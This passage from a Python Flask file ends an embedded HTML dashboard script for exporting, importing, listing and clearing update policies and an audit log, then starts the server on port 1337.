                const blob = new Blob([JSON.stringify(data, null, 2)], { type: 'application/json' });
                const url = URL.createObjectURL(blob);
                const a = document.createElement('a');
                a.href = url;
                a.download = `systems_update_policies_${Date.now()}.json`;
                a.click();
                URL.revokeObjectURL(url);
                showToast("📥 Exported policy configuration!");
            } catch (e) {
                alert("Export error: " + e);
            }
        }

        async function importPoliciesPrompt() {
            const jsonText = prompt("Paste policy configuration JSON to import:");
            if (!jsonText) return;
            try {
                const parsed = JSON.parse(jsonText);
                const res = await fetch('/api/rules/import', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(parsed)
                });
                const data = await res.json();
                if (res.ok) {
                    showToast(`📤 Imported ${data.imported_count} policies successfully!`);
                    fetchRules();
                } else {
                    alert("Import failed: " + (data.message || "Unknown error"));
                }
            } catch (e) {
                alert("Invalid JSON format: " + e);
            }
        }

        function renderAuditLog(logItems) {
            const container = document.getElementById('auditList');
            if (!container) return;

            if (logItems.length === 0) {
                container.innerHTML = '<div style="color: var(--text-muted); font-size: 0.8rem; padding: 8px;">No audit events recorded yet.</div>';
                return;
            }

            container.innerHTML = '';
            logItems.slice().reverse().forEach(item => {
                const el = document.createElement('div');
                el.className = 'audit-item';
                el.innerHTML = `
                    <span><strong>[${item.timestamp}]</strong> ${item.rule}</span>
                    <span style="color: var(--neon-green); font-weight: 700;">${item.status}</span>
                `;
                container.appendChild(el);
            });
        }

        async function removeRule(type, index) {
            try {
                const res = await fetch('/api/rules/remove', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ type: type, index: index })
                });
                if (res.ok) {
                    showToast("Policy removed.");
                    fetchRules();
                }
            } catch (e) {
                console.error("Remove rule error:", e);
            }
        }

        async function clearAllRules() {
            if (!confirm("Are you sure you want to remove all active policies?")) return;
            try {
                const res = await fetch('/api/rules/clear', { method: 'POST' });
                if (res.ok) {
                    showToast("All policies cleared.");
                    fetchRules();
                }
            } catch (e) {
                console.error("Clear rules error:", e);
            }
        }

        function showToast(msg) {
            const toast = document.getElementById('toastMessage');
            toast.textContent = msg;
            toast.style.display = 'block';
            setTimeout(() => {
                toast.style.display = 'none';
            }, 3000);
        }
    </script>
</body>
</html>
"""

def start_flask():
    logger.info("Starting Flask dashboard on port 1337...")
    app.run(host='0.0.0.0', port=1337, debug=False, use_reloader=False)
